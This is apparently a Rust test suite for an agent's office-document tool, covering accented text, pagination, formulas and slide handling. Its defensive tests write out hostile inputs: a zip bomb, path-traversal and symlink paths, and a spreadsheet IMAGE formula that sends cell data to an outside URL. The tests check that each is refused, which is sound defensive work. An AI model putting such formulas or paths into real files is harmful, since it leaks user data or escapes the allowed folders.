use std::fs;
use std::io::{Cursor, Write};
use std::path::Path;

use serde_json::{json, Value};

use super::*;

fn space() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    fs::create_dir_all(dir.path().join("Documents")).unwrap();
    dir
}

fn create(space: &Path, request: Value) -> Result<String> {
    let request: CreateRequest = serde_json::from_value(request).unwrap();
    create_document(space, &request).map(|created| created.path)
}

fn read(space: &Path, path: &str) -> Result<String> {
    let request = ReadRequest {
        path: path.into(),
        from: None,
        to: None,
        first_row: None,
    };
    read_document(space, &request)
}

fn read_error(space: &Path, path: &str) -> String {
    format!("{:#}", read(space, path).unwrap_err())
}

fn text_document() -> Value {
    json!({
        "path": "Rapport.docx",
        "title": "Bilan de l'année",
        "blocks": [
            {"type": "heading", "text": "Résultats", "level": 1},
            {"type": "paragraph", "text": [{"text": "Très "}, {"text": "bon", "bold": true}, {"text": " élève à Noël", "italic": true}]},
            {"type": "bullets", "items": ["Maths", "Français"]},
            {"type": "numbered", "items": ["Lire", "Écrire"]},
            {"type": "table", "header": ["Nom", "Note"], "rows": [["Zoé", "17"], ["Léo", "15"]]},
            {"type": "page_break"},
            {"type": "paragraph", "text": "Dernière page"}
        ]
    })
}

#[test]
fn word_document_reads_back_with_accents_structure_and_pages() {
    let space = space();
    let path = create(space.path(), text_document()).unwrap();
    assert_eq!(path, "Creations/Rapport.docx");
    let text = read(space.path(), &path).unwrap();
    for expected in [
        "# Bilan de l'année",
        "# Résultats",
        "Très bon élève à Noël",
        "- Maths",
        "- Écrire",
        "Nom | Note",
        "Zoé | 17",
        "--- Page 2 of 2 ---\nDernière page",
    ] {
        assert!(text.contains(expected), "missing {expected:?} in:\n{text}");
    }
}

#[test]
fn pdf_reads_back_with_accents_and_long_text_goes_on_next_pages() {
    let space = space();
    let long = "Une phrase très longue avec des accents éàç. ".repeat(400);
    let request = json!({
        "path": "Creations/Note.pdf",
        "title": "Café Œuvre – 5 €",
        "blocks": [
            {"type": "paragraph", "text": long},
            {"type": "bullets", "items": ["un", "deux"]},
            {"type": "table", "header": ["A", "B"], "rows": [["x", "y"]]},
            {"type": "paragraph", "text": "日本"}
        ]
    });
    let request: CreateRequest = serde_json::from_value(request).unwrap();
    let created = create_document(space.path(), &request).unwrap();
    let (path, notes) = (created.path, created.notes);
    assert!(notes[0].contains("日本"));
    let text = read(space.path(), &path).unwrap();
    assert!(text.contains("Café Œuvre"), "{text}");
    assert!(text.contains("très longue avec des accents éàç"));
    assert!(text.contains("--- Page 3 of"), "{}", &text[..300]);
}

#[test]
fn workbook_keeps_typed_cells_formulas_and_dates() {
    let space = space();
    let request = json!({
        "path": "Notes.xlsx",
        "sheets": [{
            "name": "Classe",
            "header": ["Élève", "Note", "Date"],
            "rows": [
                ["Zoé", 17.5, {"date": "2025-01-31"}],
                ["Léo", 12, {"date": "2025-02-01"}],
                ["Moyenne", {"formula": "=AVERAGE(B2:B3)", "result": 14.75}, null]
            ],
            "widths": [20, 10, 12],
            "formats": [null, "0.00", "dd/mm/yyyy"]
        }, {"name": "Vide"}]
    });
    let path = create(space.path(), request).unwrap();
    let text = read(space.path(), &path).unwrap();
    for expected in [
        "Sheet 1 of 2: Classe",
        "1\tÉlève\tNote\tDate",
        "2\tZoé\t17.5\t2025-01-31",
        "4\tMoyenne\t=AVERAGE(B2:B3) -> 14.75",
        "Sheet 2 of 2: Vide",
    ] {
        assert!(text.contains(expected), "missing {expected:?} in:\n{text}");
    }
    let request = ReadRequest {
        path,
        from: Some(2),
        to: Some(2),
        first_row: None,
    };
    let second = read_document(space.path(), &request).unwrap();
    assert!(second.contains("Vide") && !second.contains("Zoé"));
}

#[test]
fn csv_is_written_for_excel_and_read_in_any_common_format() {
    let space = space();
    let path = create(space.path(), json!({
        "path": "Liste.csv",
        "sheets": [{"name": "x", "header": ["Prénom", "Ville"], "rows": [["Zoé", "Saint-Étienne; Loire"]]}]
    })).unwrap();
    let bytes = fs::read(space.path().join(&path)).unwrap();
    assert!(bytes.starts_with(&[0xEF, 0xBB, 0xBF]));
    assert!(read(space.path(), &path)
        .unwrap()
        .contains("Zoé\tSaint-Étienne; Loire"));

    let (latin1, _, _) = encoding_rs::WINDOWS_1252.encode("Prénom,Ville\nÉlodie,Nîmes\n");
    fs::write(space.path().join("Documents/export.csv"), latin1).unwrap();
    assert!(read(space.path(), "Documents/export.csv")
        .unwrap()
        .contains("Élodie\tNîmes"));
}

#[test]
fn word_files_written_by_word_are_understood() {
    let space = space();
    let xml = r#"<w:document xmlns:w="x"><w:body>
        <w:p><w:pPr><w:pStyle w:val="Titre1"/></w:pPr><w:r><w:t>Tom &amp; Jerry</w:t></w:r></w:p>
        <w:p><w:r><w:t>page un</w:t><w:tab/><w:t>fin</w:t></w:r></w:p>
        <w:p><w:r><w:br w:type="page"/><w:lastRenderedPageBreak/><w:t>page deux</w:t></w:r></w:p>
    </w:body></w:document>"#;
    fs::write(
        space.path().join("Documents/a.docx"),
        zip_of(&[("word/document.xml", xml.as_bytes())]),
    )
    .unwrap();
    let text = read(space.path(), "Documents/a.docx").unwrap();
    assert!(
        text.contains(
            "--- Page 1 of 2 ---\n# Tom & Jerry\npage un\tfin\n\n--- Page 2 of 2 ---\npage deux"
        ),
        "{text}"
    );
}

fn zip_of(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in entries {
        zip.start_file(*name, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(data).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

#[test]
fn unreadable_files_get_a_plain_explanation() {
    let space = space();
    let documents = space.path().join("Documents");
    let mut encrypted_office = vec![0xD0, 0xCF, 0x11, 0xE0];
    encrypted_office.extend([0; 64]);
    fs::write(documents.join("secret.docx"), encrypted_office).unwrap();
    fs::write(documents.join("broken.docx"), b"not a zip").unwrap();
    fs::write(documents.join("broken.xlsx"), zip_of(&[("a.txt", b"x")])).unwrap();
    fs::write(documents.join("broken.pdf"), b"%PDF-1.4 garbage").unwrap();
    fs::write(documents.join("locked.pdf"), b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R /Encrypt << /Filter /Standard /V 1 /R 2 >> >>\n%%EOF").unwrap();
    fs::write(documents.join("notes.exe"), b"MZ").unwrap();
    assert!(read_error(space.path(), "Documents/secret.docx").contains("password"));
    assert!(read_error(space.path(), "Documents/broken.docx").contains("damaged"));
    assert!(read_error(space.path(), "Documents/broken.xlsx").contains("cannot be opened"));
    assert!(read_error(space.path(), "Documents/broken.pdf").contains("cannot be read"));
    assert!(read_error(space.path(), "Documents/locked.pdf").contains("cannot be read"));
    assert!(read_error(space.path(), "Documents/notes.exe").contains("cannot be read"));
    assert!(read_error(space.path(), "Documents/missing.docx").contains("not found"));
}

#[test]
fn zip_bomb_is_refused_before_it_is_unpacked() {
    let space = space();
    let bomb = vec![b' '; 150 * 1024 * 1024];
    let bytes = zip_of(&[("word/document.xml", &bomb)]);
    assert!(bytes.len() < 1024 * 1024);
    fs::write(space.path().join("Documents/bomb.docx"), bytes).unwrap();
    assert!(read_error(space.path(), "Documents/bomb.docx").contains("too large"));
}

/// Reads a whole file the way the agent does: following the "read the rest with" messages.
fn read_everything(space: &Path, path: &str) -> String {
    let mut request = ReadRequest {
        path: path.into(),
        from: None,
        to: None,
        first_row: None,
    };
    let mut all = String::new();
    loop {
        let text = read_document(space, &request).unwrap();
        assert!(text.chars().count() < MAX_OUTPUT_CHARS + 300);
        all.push_str(&text);
        let Some(cut) = text.split("Read the rest with from=").nth(1) else {
            return all;
        };
        let mut numbers = cut
            .split(|c: char| !c.is_ascii_digit())
            .filter(|n| !n.is_empty());
        request.from = numbers.next().map(|n| n.parse().unwrap());
        request.first_row = numbers.next().map(|n| n.parse().unwrap());
    }
}

#[test]
fn long_files_can_be_read_to_the_end_by_following_the_messages() {
    let space = space();
    let paragraphs: Vec<Value> = (1..=1500)
        .map(|n| json!({"type": "paragraph", "text": format!("Paragraphe numéro {n}")}))
        .collect();
    create(
        space.path(),
        json!({"path": "Long.docx", "blocks": paragraphs}),
    )
    .unwrap();
    let docx = read_everything(space.path(), "Creations/Long.docx");
    let lines: std::collections::HashSet<&str> = docx.lines().collect();
    assert!((1..=1500).all(|n| lines.contains(format!("Paragraphe numéro {n}").as_str())));

    let rows = |letter: &str| -> Vec<Value> {
        (1..=1500)
            .map(|n| json!([format!("Ligne {letter} {n}")]))
            .collect()
    };
    let sheets = json!([{"name": "A", "rows": rows("A")}, {"name": "B", "rows": rows("B")}]);
    create(space.path(), json!({"path": "Deux.xlsx", "sheets": sheets})).unwrap();
    let book = read_everything(space.path(), "Creations/Deux.xlsx");
    let lines: std::collections::HashSet<&str> = book.lines().collect();
    for letter in ["A", "B"] {
        assert!(
            (1..=1500).all(|n| lines.contains(format!("{n}\tLigne {letter} {n}").as_str())),
            "rows of sheet {letter} are missing"
        );
    }
}

#[test]
fn only_files_of_the_space_are_read_and_only_creations_are_written() {
    let space = space();
    let outside = tempfile::tempdir().unwrap();
    fs::write(outside.path().join("secret.csv"), "a,b").unwrap();
    for path in [
        outside
            .path()
            .join("secret.csv")
            .to_string_lossy()
            .into_owned(),
        format!(
            "../{}/secret.csv",
            outside.path().file_name().unwrap().to_string_lossy()
        ),
    ] {
        assert!(
            read_error(space.path(), &path).contains("outside"),
            "{path}"
        );
    }
    for path in ["../x.docx", "/tmp/x.docx", "a/../../x.docx", ""] {
        let mut request = text_document();
        request["path"] = path.into();
        assert!(
            create(space.path(), request).is_err(),
            "{path:?} was accepted"
        );
    }
    assert!(!space.path().join("Documents/x.docx").exists());

    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        fs::create_dir_all(space.path().join("Creations")).unwrap();
        symlink(outside.path(), space.path().join("Documents/link")).unwrap();
        symlink(outside.path(), space.path().join("Creations/out")).unwrap();
        assert!(read_error(space.path(), "Documents/link/secret.csv").contains("outside"));
        let mut request = text_document();
        request["path"] = "out/x.docx".into();
        assert!(create(space.path(), request).is_err());
        assert!(!outside.path().join("x.docx").exists());
    }
}

#[test]
fn an_existing_creation_is_replaced_only_when_asked() {
    let space = space();
    create(space.path(), text_document()).unwrap();
    let error = create(space.path(), text_document())
        .unwrap_err()
        .to_string();
    assert!(error.contains("already exists") && error.contains("replace"));

    let mut request = text_document();
    request["replace"] = true.into();
    request["title"] = "Nouvelle version".into();
    let path = create(space.path(), request).unwrap();
    assert!(read(space.path(), &path)
        .unwrap()
        .contains("Nouvelle version"));
    let leftovers = fs::read_dir(space.path().join("Creations"))
        .unwrap()
        .count();
    assert_eq!(leftovers, 1);
}

fn part(space: &Path, path: &str, name: &str) -> String {
    let mut zip = zip::ZipArchive::new(fs::File::open(space.join(path)).unwrap()).unwrap();
    std::io::read_to_string(zip.by_name(name).unwrap()).unwrap()
}

#[test]
fn a_word_that_mixes_styles_stays_whole_and_french_signs_do_not_start_a_line() {
    let space = space();
    let text =
        json!([{"text": "L'"}, {"text": "objectif", "bold": true}, {"text": ", « lire » : oui !"}]);
    for path in ["Note.pdf", "Note.docx"] {
        let blocks = json!([{"type": "paragraph", "text": text}]);
        let path = create(space.path(), json!({"path": path, "blocks": blocks})).unwrap();
        let text = read(space.path(), &path).unwrap();
        let plain = text.replace('\u{a0}', " ");
        assert!(plain.contains("L'objectif, « lire » : oui !"), "{text:?}");
    }
    let word = read(space.path(), "Creations/Note.docx").unwrap();
    assert!(
        word.contains("«\u{a0}lire\u{a0}»\u{a0}: oui\u{a0}!"),
        "{word:?}"
    );
}

#[test]
fn word_table_follows_its_content_inside_the_margins() {
    let space = space();
    let table = json!({"type": "table", "header": ["Nom", "Remarque"], "rows": [["Zoé", "Des progrès à l'oral, doit relire ses copies avant de les rendre"]]});
    let path = create(
        space.path(),
        json!({"path": "Notes.docx", "blocks": [table]}),
    )
    .unwrap();
    let document = part(space.path(), &path, "word/document.xml");
    let widths: Vec<usize> = document
        .split("<w:gridCol w:w=\"")
        .skip(1)
        .map(|rest| rest.split('"').next().unwrap().parse().unwrap())
        .collect();
    assert!(widths[1] > 3 * widths[0], "{widths:?}");
    assert!(
        widths.iter().sum::<usize>() <= 11906 - 2 * 1417,
        "{widths:?}"
    );
}

#[test]
fn a_formula_typed_as_text_calculates_unless_it_contacts_an_address() {
    let space = space();
    let sheet = |cell: Value| json!({"path": "Budget.xlsx", "replace": true, "sheets": [{"name": "A", "rows": [[2, cell]]}]});
    let path = create(space.path(), sheet(json!("=A1*2"))).unwrap();
    let xml = part(space.path(), &path, "xl/worksheets/sheet1.xml");
    // No result was given: an empty cell, never a wrong 0.
    assert!(xml.contains("<f>A1*2</f><v></v>"), "{xml}");
    let leak = "=IMAGE(\"https://example.com/?\"&A1)";
    create(space.path(), sheet(json!(leak))).unwrap();
    assert!(!part(space.path(), &path, "xl/worksheets/sheet1.xml").contains("<f>"));
    let refused = create(space.path(), sheet(json!({"formula": leak}))).unwrap_err();
    assert!(refused.to_string().contains("Internet"), "{refused}");
}

fn presentation() -> Value {
    json!({
        "path": "Cours.pptx",
        "title": "La Révolution française",
        "subtitle": "Classe de 4e",
        "slides": [
            {"title": "Les causes"},
            {"title": "Trois ordres", "blocks": [
                {"type": "bullets", "items": ["Le clergé & la noblesse", [{"text": "Le "}, {"text": "tiers état", "bold": true}]]},
                {"type": "table", "header": ["Date", "Événement"], "rows": [["14 juillet 1789", "Prise de la Bastille"]]}
            ], "notes": "Laisser deux minutes.\nRelire la page 42."},
            {"title": "Avant et après", "blocks": [{"type": "paragraph", "text": "Des sujets"}], "right": [{"type": "numbered", "items": ["Des citoyens"]}]}
        ]
    })
}

#[test]
fn a_presentation_reads_back_with_its_notes() {
    let space = space();
    let path = create(space.path(), presentation()).unwrap();
    let text = read(space.path(), &path).unwrap();
    let mut rest = text.as_str();
    for expected in [
        "La Révolution française",
        "Classe de 4e",
        "Les causes",
        "Le clergé & la noblesse",
        "Le tiers état",
        "14 juillet 1789",
        "Prise de la Bastille",
        "[Notes] Laisser deux minutes.",
        "[Notes] Relire la page 42.",
        "Des sujets",
        "Des citoyens",
    ] {
        let found = rest.find(expected);
        rest = &rest[found.unwrap_or_else(|| panic!("{expected} is missing in {text}"))..];
    }
}

#[test]
fn slides_moved_by_the_user_are_read_in_their_new_order() {
    let space = space();
    let path = create(space.path(), presentation()).unwrap();
    let order = part(space.path(), &path, "ppt/presentation.xml");
    let moved = order
        .replace(r#"id="256" r:id="rId2""#, "FIRST")
        .replace(r#"id="259" r:id="rId5""#, r#"id="256" r:id="rId2""#);
    let file = fs::read(space.path().join(&path)).unwrap();
    let mut old = zip::ZipArchive::new(Cursor::new(file)).unwrap();
    let mut entries = Vec::new();
    for index in 0..old.len() {
        let mut entry = old.by_index(index).unwrap();
        let mut bytes = Vec::new();
        std::io::Read::read_to_end(&mut entry, &mut bytes).unwrap();
        entries.push((entry.name().unwrap().to_string(), bytes));
    }
    for (name, bytes) in &mut entries {
        if name == "ppt/presentation.xml" {
            *bytes = moved
                .replace("FIRST", r#"id="259" r:id="rId5""#)
                .into_bytes();
        }
    }
    let entries: Vec<(&str, &[u8])> = entries
        .iter()
        .map(|(name, bytes)| (name.as_str(), bytes.as_slice()))
        .collect();
    fs::write(space.path().join("Documents/moved.pptx"), zip_of(&entries)).unwrap();
    let text = read(space.path(), "Documents/moved.pptx").unwrap();
    assert!(
        text.find("Avant et après").unwrap() < text.find("Les causes").unwrap(),
        "{text}"
    );
    assert!(
        text.find("Les causes").unwrap() < text.find("La Révolution française").unwrap(),
        "{text}"
    );
}

/// A photo of 40 x 30, with the way a phone says how to turn it.
fn photo(orientation: u8) -> Vec<u8> {
    let mut bytes = vec![0xFF, 0xD8, 0xFF, 0xE1, 0, 34];
    bytes.extend(b"Exif\0\0MM\0*\0\0\0\x08\0\x01\x01\x12\0\x03\0\0\0\x01\0");
    bytes.extend([orientation, 0, 0, 0, 0, 0, 0]);
    bytes.extend([
        0xFF, 0xC0, 0, 17, 8, 0, 30, 0, 40, 3, 1, 0x22, 0, 2, 0x11, 1, 3, 0x11, 1, 0xFF, 0xD9,
    ]);
    bytes
}

#[test]
fn a_phone_photo_stands_upright_on_its_slide() {
    let space = space();
    fs::write(space.path().join("Documents/photo.jpg"), photo(6)).unwrap();
    let slide = json!({"title": "Sortie", "image": "Documents/photo.jpg"});
    let path = create(space.path(), json!({"path": "a.pptx", "slides": [slide]})).unwrap();
    let xml = part(space.path(), &path, "ppt/slides/slide1.xml");
    // Turned by a quarter, the photo is as high as the slide allows: its width in the file is 364 points.
    assert!(xml.contains(r#"<a:xfrm rot="5400000">"#), "{xml}");
    assert!(xml.contains(r#"cx="4622800" cy="3467100""#), "{xml}");

    fs::write(space.path().join("Documents/notes.txt"), "not a picture").unwrap();
    let outside = space
        .path()
        .parent()
        .unwrap()
        .join(format!("claake-{}.jpg", uuid::Uuid::new_v4()));
    fs::write(&outside, photo(1)).unwrap();
    for (image, reason) in [
        ("Documents/notes.txt", "not PNG"),
        (outside.to_str().unwrap(), "outside the project"),
    ] {
        let slide = json!({"title": "Sortie", "image": image});
        let error = create(space.path(), json!({"path": "b.pptx", "slides": [slide]})).unwrap_err();
        assert!(format!("{error:#}").contains(reason), "{error:#}");
    }
    fs::remove_file(outside).unwrap();
}

#[test]
fn a_slide_adapts_its_text_and_refuses_what_a_room_cannot_read() {
    let space = space();
    let deck = |path: &str, bullets: usize| {
        let items = vec!["Une idée importante que tout le monde doit pouvoir lire depuis le fond de la salle, sans effort"; bullets];
        json!({"path": path, "slides": [{"title": "Résumé", "blocks": [{"type": "bullets", "items": items}]}]})
    };
    let size = |path: &str| {
        let xml = part(space.path(), path, "ppt/slides/slide1.xml");
        xml.split(r#"sz=""#).nth(1).unwrap()[..4]
            .parse::<u32>()
            .unwrap()
    };
    let short = size(&create(space.path(), deck("short.pptx", 2)).unwrap());
    let long = size(&create(space.path(), deck("long.pptx", 7)).unwrap());
    assert!(short > long && long >= 1400, "{short} {long}");
    let error = format!(
        "{:#}",
        create(space.path(), deck("full.pptx", 20)).unwrap_err()
    );
    assert!(
        error.contains("The slide \"Résumé\"") && error.contains("another slide"),
        "{error}"
    );
}

#[test]
fn white_text_stays_readable_on_the_colour_asked_for() {
    let space = space();
    let main_color = |color: &str| {
        let mut deck = presentation();
        deck["color"] = json!(color);
        deck["replace"] = json!(true);
        let theme = part(
            space.path(),
            &create(space.path(), deck)?,
            "ppt/theme/theme1.xml",
        );
        Ok::<_, anyhow::Error>(
            theme
                .split(r#"<a:accent1><a:srgbClr val=""#)
                .nth(1)
                .unwrap()[..6]
                .to_string(),
        )
    };
    assert_eq!(main_color("#1F4E79").unwrap(), "1F4E79");
    let yellow = main_color("FFD500").unwrap();
    assert!(yellow.as_str() < "FFD500", "{yellow}");
    assert!(format!("{:#}", main_color("yellow").unwrap_err()).contains("Write it like"));
}
